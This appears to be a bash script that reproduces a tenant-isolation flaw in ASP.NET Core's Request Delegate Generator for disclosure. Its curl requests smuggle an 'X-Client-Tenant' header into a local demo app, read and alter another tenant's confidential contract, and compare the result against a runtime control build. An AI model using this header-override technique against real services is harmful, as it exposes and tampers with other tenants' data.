#!/usr/bin/env bash
set -euo pipefail

ROOT=$(cd -- "$(dirname -- "${BASH_SOURCE[0]}")" && pwd)
cd "$ROOT"

PROJECT=RdgAsParametersAttributePrecedence.csproj
OUTPUT="$ROOT/evidence"
TOOLS="$ROOT/.poc-tools"
GENERATED_URL=http://127.0.0.1:5120
RUNTIME_URL=http://127.0.0.1:5121

for command in dotnet curl node npm grep sha256sum; do
  command -v "$command" >/dev/null || {
    echo "Missing required command: $command" >&2
    exit 1
  }
done

sdk=$(dotnet --version)
[[ "$sdk" == "11.0.101" ]] || {
  echo "Expected .NET SDK 11.0.101; found $sdk" >&2
  exit 1
}

dotnet --list-runtimes | grep -q '^Microsoft.AspNetCore.App 11\.0\.1 ' || {
  echo "Microsoft.AspNetCore.App runtime 11.0.1 is required." >&2
  exit 1
}

rm -rf "$OUTPUT" "$TOOLS" "$ROOT/bin" "$ROOT/obj"
mkdir -p "$OUTPUT" "$TOOLS"
dotnet --info > "$OUTPUT/dotnet-info.txt"

dotnet build "$PROJECT" -c Release -p:RdgEnabled=true \
  -p:BaseIntermediateOutputPath=obj/generated/ -o bin/generated --nologo
dotnet build "$PROJECT" -c Release -p:RdgEnabled=false \
  -p:BaseIntermediateOutputPath=obj/runtime/ -o bin/runtime --nologo

npm --prefix "$TOOLS" init -y >/dev/null
npm --prefix "$TOOLS" install --no-audit --no-fund playwright >/dev/null
"$TOOLS/node_modules/.bin/playwright" install --with-deps chromium
cp capture.mjs "$TOOLS/capture.mjs"

server_pid=''
stop_server() {
  if [[ -n "${server_pid:-}" ]]; then
    kill "$server_pid" 2>/dev/null || true
    wait "$server_pid" 2>/dev/null || true
    server_pid=''
  fi
}
trap stop_server EXIT INT TERM

start_server() {
  local dll=$1
  local url=$2
  local log=$3

  ASPNETCORE_URLS="$url" \
    dotnet exec --fx-version 11.0.1 "$dll" > "$log" 2>&1 &
  server_pid=$!

  for _ in $(seq 1 60); do
    if curl -fsS "$url/health" >/dev/null; then
      return 0
    fi
    sleep 1
  done

  cat "$log" >&2
  return 1
}

start_server "$ROOT/bin/generated/RdgAsParametersAttributePrecedence.dll" \
  "$GENERATED_URL" "$OUTPUT/generated-server.log"

curl -sS -D "$OUTPUT/preauth-headers.txt" -o /dev/null \
  -H 'X-Client-Tenant: employee' "$GENERATED_URL/contracts"
grep -Eq '^HTTP/.* 302' "$OUTPUT/preauth-headers.txt"

curl -sS -L -c "$OUTPUT/generated-cookie.jar" -b "$OUTPUT/generated-cookie.jar" \
  "$GENERATED_URL/login?returnUrl=%2Fworkspace" \
  -o "$OUTPUT/generated-workspace.html"

generated_get_code=$(curl -sS -b "$OUTPUT/generated-cookie.jar" \
  -H 'X-Client-Tenant: employee' \
  -D "$OUTPUT/generated-get-headers.txt" \
  -o "$OUTPUT/generated-get.html" \
  -w '%{http_code}' "$GENERATED_URL/contracts")
[[ "$generated_get_code" == "200" ]]
grep -F 'Employee Benefits Ltd' "$OUTPUT/generated-get.html" >/dev/null
grep -F 'Renewal discount approved — confidential' "$OUTPUT/generated-get.html" >/dev/null

generated_post_code=$(curl -sS -b "$OUTPUT/generated-cookie.jar" \
  -H 'X-Client-Tenant: employee' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=Approved+by+external+partner' \
  -D "$OUTPUT/generated-post-headers.txt" \
  -o "$OUTPUT/generated-post.html" \
  -w '%{http_code}' "$GENERATED_URL/contracts/status")
[[ "$generated_post_code" == "200" ]]
grep -F 'Approved by external partner' "$OUTPUT/generated-post.html" >/dev/null

# Restart the generated application before the browser replay so the raw
# START/EXPLOIT/RESULT series begins from pristine in-memory state.
stop_server
start_server "$ROOT/bin/generated/RdgAsParametersAttributePrecedence.dll" \
  "$GENERATED_URL" "$OUTPUT/generated-browser-server.log"

(
  cd "$TOOLS"
  OUTPUT_DIR="$OUTPUT" BASE_URL="$GENERATED_URL" node capture.mjs
)

stop_server

grep -F 'CONTRACT_READ mode=generated' "$OUTPUT/generated-server.log" \
  | grep -F 'authenticated=attacker' \
  | grep -F 'trusted=attacker' \
  | grep -F 'client=employee' \
  | grep -F 'bound=employee' >/dev/null
grep -F 'CONTRACT_WRITE mode=generated' "$OUTPUT/generated-server.log" \
  | grep -F 'bound=employee' >/dev/null

start_server "$ROOT/bin/runtime/RdgAsParametersAttributePrecedence.dll" \
  "$RUNTIME_URL" "$OUTPUT/runtime-server.log"

curl -sS -L -c "$OUTPUT/runtime-cookie.jar" -b "$OUTPUT/runtime-cookie.jar" \
  "$RUNTIME_URL/login?returnUrl=%2Fworkspace" \
  -o "$OUTPUT/runtime-workspace.html"

runtime_get_code=$(curl -sS -b "$OUTPUT/runtime-cookie.jar" \
  -H 'X-Client-Tenant: employee' \
  -D "$OUTPUT/runtime-get-headers.txt" \
  -o "$OUTPUT/runtime-get.html" \
  -w '%{http_code}' "$RUNTIME_URL/contracts")
[[ "$runtime_get_code" == "200" ]]
grep -F 'External Services' "$OUTPUT/runtime-get.html" >/dev/null
! grep -F 'Employee Benefits Ltd' "$OUTPUT/runtime-get.html" >/dev/null
! grep -F 'Renewal discount approved' "$OUTPUT/runtime-get.html" >/dev/null

runtime_post_code=$(curl -sS -b "$OUTPUT/runtime-cookie.jar" \
  -H 'X-Client-Tenant: employee' \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'status=Runtime+control+update' \
  -D "$OUTPUT/runtime-post-headers.txt" \
  -o "$OUTPUT/runtime-post.html" \
  -w '%{http_code}' "$RUNTIME_URL/contracts/status")
[[ "$runtime_post_code" == "200" ]]
grep -F 'External Services' "$OUTPUT/runtime-post.html" >/dev/null
grep -F 'Runtime control update' "$OUTPUT/runtime-post.html" >/dev/null
! grep -F 'Employee Benefits Ltd' "$OUTPUT/runtime-post.html" >/dev/null

stop_server

grep -F 'CONTRACT_READ mode=runtime' "$OUTPUT/runtime-server.log" \
  | grep -F 'authenticated=attacker' \
  | grep -F 'trusted=attacker' \
  | grep -F 'client=employee' \
  | grep -F 'bound=attacker' >/dev/null
grep -F 'CONTRACT_WRITE mode=runtime' "$OUTPUT/runtime-server.log" \
  | grep -F 'bound=attacker' >/dev/null

{
  echo "EVIDENCE_STATUS=FINAL_REPLAY_PASS"
  echo "TARGET_SDK=11.0.101"
  echo "TARGET_RUNTIME=Microsoft.AspNetCore.App 11.0.1"
  echo "SOURCE_TAG=v11.0.1"
  echo "SOURCE_COMMIT=eaa350d1b3433cb72cdc1c80529274914e73374e"
  echo "WORKFLOW_COMMIT=${GITHUB_SHA:-local}"
  echo
  echo "=== GENERATED SECURITY EVENTS ==="
  grep -E 'CONTRACT_READ|CONTRACT_WRITE' "$OUTPUT/generated-server.log"
  grep -E 'CONTRACT_READ|CONTRACT_WRITE' "$OUTPUT/generated-browser-server.log"
  echo
  echo "=== RUNTIME CONTROL EVENTS ==="
  grep -E 'CONTRACT_READ|CONTRACT_WRITE' "$OUTPUT/runtime-server.log"
  echo
  echo "=== HTTP CONTROLS ==="
  echo "preauth=302"
  echo "generated_get=$generated_get_code"
  echo "generated_post=$generated_post_code"
  echo "runtime_get=$runtime_get_code"
  echo "runtime_post=$runtime_post_code"
  echo
  echo "=== SCREENSHOT CAPTURE ==="
  echo "browser=Playwright Chromium"
  echo "viewport=1440x900"
  echo "context=fresh single uninterrupted browser context"
  echo "attacker_header=X-Client-Tenant: employee"
  echo "server_overwrite=X-Trusted-Tenant: attacker"
  echo "capture_api=page.screenshot(fullPage=true)"
  echo "image_processing=none"
  echo "overlays=none"
  echo "annotations=none"
  echo "cropping=none"
  echo "compositing=none"
  echo "helper_labels=none"
} > "$OUTPUT/runtime-evidence.txt"

cp "$PROJECT" Program.cs run-poc.sh capture.mjs global.json "$OUTPUT/"
(
  cd "$OUTPUT"
  sha256sum \
    "$PROJECT" Program.cs run-poc.sh capture.mjs global.json \
    01-start.png 02-exploit.png 03-result.png \
    dotnet-info.txt generated-server.log generated-browser-server.log runtime-server.log \
    generated-get.html generated-post.html \
    runtime-get.html runtime-post.html runtime-evidence.txt \
    | sort > SHA256SUMS
)

printf '\nReproduction passed.\n'
printf 'Raw attacker-view screenshots:\n'
printf '  %s\n' "$OUTPUT/01-start.png" "$OUTPUT/02-exploit.png" "$OUTPUT/03-result.png"
printf 'Runtime evidence: %s\n' "$OUTPUT/runtime-evidence.txt"
